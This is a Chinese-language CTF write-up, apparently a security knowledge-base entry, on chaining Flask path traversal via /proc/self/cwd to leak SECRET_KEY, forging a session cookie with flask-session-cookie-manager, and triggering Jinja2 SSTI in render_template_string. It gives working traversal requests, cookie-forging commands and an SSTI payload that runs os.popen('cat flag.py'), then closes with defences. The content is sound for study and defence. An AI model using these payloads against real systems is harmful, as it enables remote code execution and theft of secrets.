---
id: web-python-ssti-flask-file-read-secret-key-session-forge
title: Flask 任意文件读取泄露 SECRET_KEY：伪造 session n1code 绕过输入过滤触发 render_template_string SSTI
type: scenario
domain: web
path: web/python/ssti
technique: flask-file-read-secret-key-session-forge-ssti
aliases:
- Flask SECRET_KEY 泄露伪造 session
- key.py 读取 appkey
- /proc/self/cwd 读源码
- flask-session-cookie-manager
- n1code 过滤绕过
- render_template_string SSTI
- afr_3
tags:
- python
- flask
- jinja2
- ssti
- session-forgery
- file-read
- proc-self
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V759
  verified_at: '2026-11-14T13:57:17+08:00'
  notes: '已对照原文与图10-17核对：/proc/self/cmdline、server.py、key.py 的 key 值、session 解码 {''n1code'': None}、伪造 payload 与 n1code=aaa 请求、回显 n1book{afr_3_solved} 均与截图一致；已补充 article 路由 if page.find(''flag'')>=0 拦截细节；文章 payload [40]/[71] 下标随 Python 版本变化，未本地复跑。'
---

## 一句话结论

Flask 应用的文件读取接口可用 `../../../../../proc/self/cwd/` 读到自身源码与 `key.py`，从而拿到 `app.secret_key`；由于 `n1code` 输入过滤（删除 `.`、`_`、`{`、`}`）只作用于 POST 参数、不作用于 session 值，攻击者可用 flask-session-cookie-manager 直接伪造含 SSTI payload 的 `n1code` session，`render_template_string` 渲染时执行任意 Jinja2 表达式并读走 flag。

## 原理

- **/proc/self 信息泄露**：Linux 下 `/proc/self/cmdline` 给出当前进程命令行（可确认 `python server.py`），`/proc/self/cwd/` 是指向进程工作目录的符号链接；路径穿越 `../../../../../proc/self/cwd/server.py` 可读取服务端源码，`/proc/self/cwd/key.py` 可读取同目录密钥文件。同源码的 article 路由用 `if page.find('flag') >= 0: page = 'notallowed.txt'` 过滤含 `flag` 的路径，因此无法经该读取接口直接读 `flag.py`，flag 只能靠后续 SSTI 读出（对应原文“任意文件读取漏洞被过滤了关键词 flag”）。
- **SECRET_KEY 的作用**：Flask 默认客户端 session 用 `itsdangerous` 以 `SECRET_KEY` 做 HMAC 签名；session 内容 base64 可读但不加密。拿到 key 后即可为任意 session 字典生成合法签名，服务端无法区分。
- **过滤只作用于输入点**：`n1code = request.form.get("n1code")` 后执行 `replace(".","").replace("_","").replace("{","").replace("}","")`，这段过滤只处理 POST 表单值；而 SSTI 渲染的是 `session['n1code']`。伪造的 cookie 把 payload 直接写进 session，完全绕开该过滤。
- **SSTI 触发点**：`template = "<h1>N1 Page</h1> ... Hello : %s ..." % session['n1code']` 后 `render_template_string(template)`；`%s` 拼接的字符串被 Jinja2 当模板编译，`{{...}}` 表达式执行。
- **flag 读取**：源码 `execfile('flag.py'); FLAG = flag`，flag 在 `flag.py`；SSTI 里用 `('flag.py').read()` 即可读出（文章 payload 用 `__subclasses__()[40]` 的 file 类；不同 Python 版本下标需调整）。

## 触发条件

- 存在任意文件读取/路径穿越接口，且能读到进程工作目录（`/proc/self/cwd/...`）下的源码、配置文件/密钥文件。
- Flask 应用使用客户端 session 且 `SECRET_KEY` 可从源码/配置中读到。
- 存在 `render_template_string`（或等价 Jinja2 动态模板）渲染用户可控数据（含 session 值）的 SSTI 点。
- 输入侧过滤仅在参数入口执行，session 等二级来源未再次校验（本链核心）。

## 利用步骤

1. 尝试 `/article?name=article` 等正常请求，确认文件读取接口与参数；用 `/article?name=../../../../../proc/self/cmdline` 确认进程与脚本。
2. 读源码：`/article?name=../../../../../proc/self/cwd/server.py`，审计路由、过滤逻辑与 session/SSTI 点。
3. 读密钥：`/article?name=../../../../../proc/self/cwd/key.py` → `key = 'Drmhze6EPcv0fN_81Bj-nA'`。
4. 取当前 session cookie，用 flask-session-cookie-manager 解码确认格式。

```bash
python3 flask_session_cookie_manager3.py decode -c '<cookie>' -s 'Drmhze6EPcv0fN_81Bj-nA'
# → {'n1code': None}
```

5. 伪造含 SSTI payload 的 session（payload 里 `.`/`_`/`{}` 不受输入过滤影响）：

```bash
python3 flask_session_cookie_manager3.py encode -s 'Drmhze6EPcv0fN_81Bj-nA' \
  -t "{'n1code': '{{''.__class__.__mro__[2].__subclasses__()[71].__init__.__globals__['os'].popen('cat flag.py').read()}}'}"
```

6. 携带新 cookie 访问 `/n1page`（POST 任意 `n1code`，值会被过滤但不影响 session），页面渲染时执行 payload，得到 `flag.py` 内容。

## PoC

```text
GET /article?name=../../../../../proc/self/cmdline        → python server.py
GET /article?name=../../../../../proc/self/cwd/server.py  → flask 源码（路由、过滤、render_template_string）
GET /article?name=../../../../../proc/self/cwd/key.py     → key = 'Drmhze6EPcv0fN_81Bj-nA'

# 服务端关键逻辑
n1code = request.form.get("n1code")
n1code = n1code.replace(".","").replace("_","").replace("{","").replace("}","")
if "n1code" not in session or session['n1code'] is None:
    session['n1code'] = n1code
if session['n1code'] is not None:
    template = '''... Hello : %s ...''' % session['n1code']
return render_template_string(template)

# 伪造 session
python3 flask_session_cookie_manager3.py encode -s "Drmhze6EPcv0fN_81Bj-nA" \
  -t "{'n1code': '{{''.__class__.__mro__[2].__subclasses__()[71].__init__.__globals__['os'].popen('cat flag.py').read()}}'}"

# 携带新 session 访问 /n1page（POST n1code=aaa）
→ Hello : #!/usr/bin/python flag = 'n1book{afr_3_solved}'
```

原文环境为 Python 2（`execfile`），`__subclasses__()[40]` / `[71]` 的下标随运行时不同需调整；也可直接用 `{{''.__class__.__mro__[2].__subclasses__()}}` 枚举 `file`/`os._wrap_close` 等类。

## 变体与关联

- **SECRET_KEY 泄露面**：页面源码、`.git`、备份文件、附件源码、错误页；见 [[web-python-ssti-jinja2-adjacent-literal-flask-session-forge]]（泄露后伪造 admin session 并绕过 SSTI 关键字黑名单）。
- **弱 SECRET_KEY 爆破**：`flask-unsign --unsign --wordlist`，见 [[web-python-framework-flask-session-weak-secret-bruteforce-forge-enum]]。
- **文件读取前置**：/proc/self/cwd 与源码读取见 [[web-generic-file-inclusion-node-archiver-bookids-zip-traversal]]、[[web-generic-file-inclusion-flask-sendfile-download-traversal]]。
- **SSTI 回显受限**：无回显时写静态目录再访问，或走 DNS/HTTP 外带。

## 检测与防御

- 文件读取/下载接口使用白名单，禁止 `../` 与绝对路径；对 `/proc`、`/etc`、源码目录访问做拦截；`open` 前 `realpath` 校验必须在允许目录内。
- 不在源码目录放置密钥文件；`SECRET_KEY` 从环境变量/密钥管理服务读取，定期轮换；泄露后立即轮换使旧 session 全部失效。
- 不把用户可控数据（含 session 值）拼接进 `render_template_string`；必须动态模板时使用沙箱环境（Jinja2 SandboxedEnvironment）并限制可用类/属性。
- 输入过滤应在所有信任边界执行（参数、cookie、session、header），不能只过滤 POST 表单；对 session 内容也做类型/白名单校验。
- 监控 Web 进程对 `/proc/self/cwd`、`/proc/<pid>/` 的读取（EDR/审计），异常 Jinja2 表达式（`__class__`、`__subclasses__`、`__globals__`）请求与 cookie 篡改。
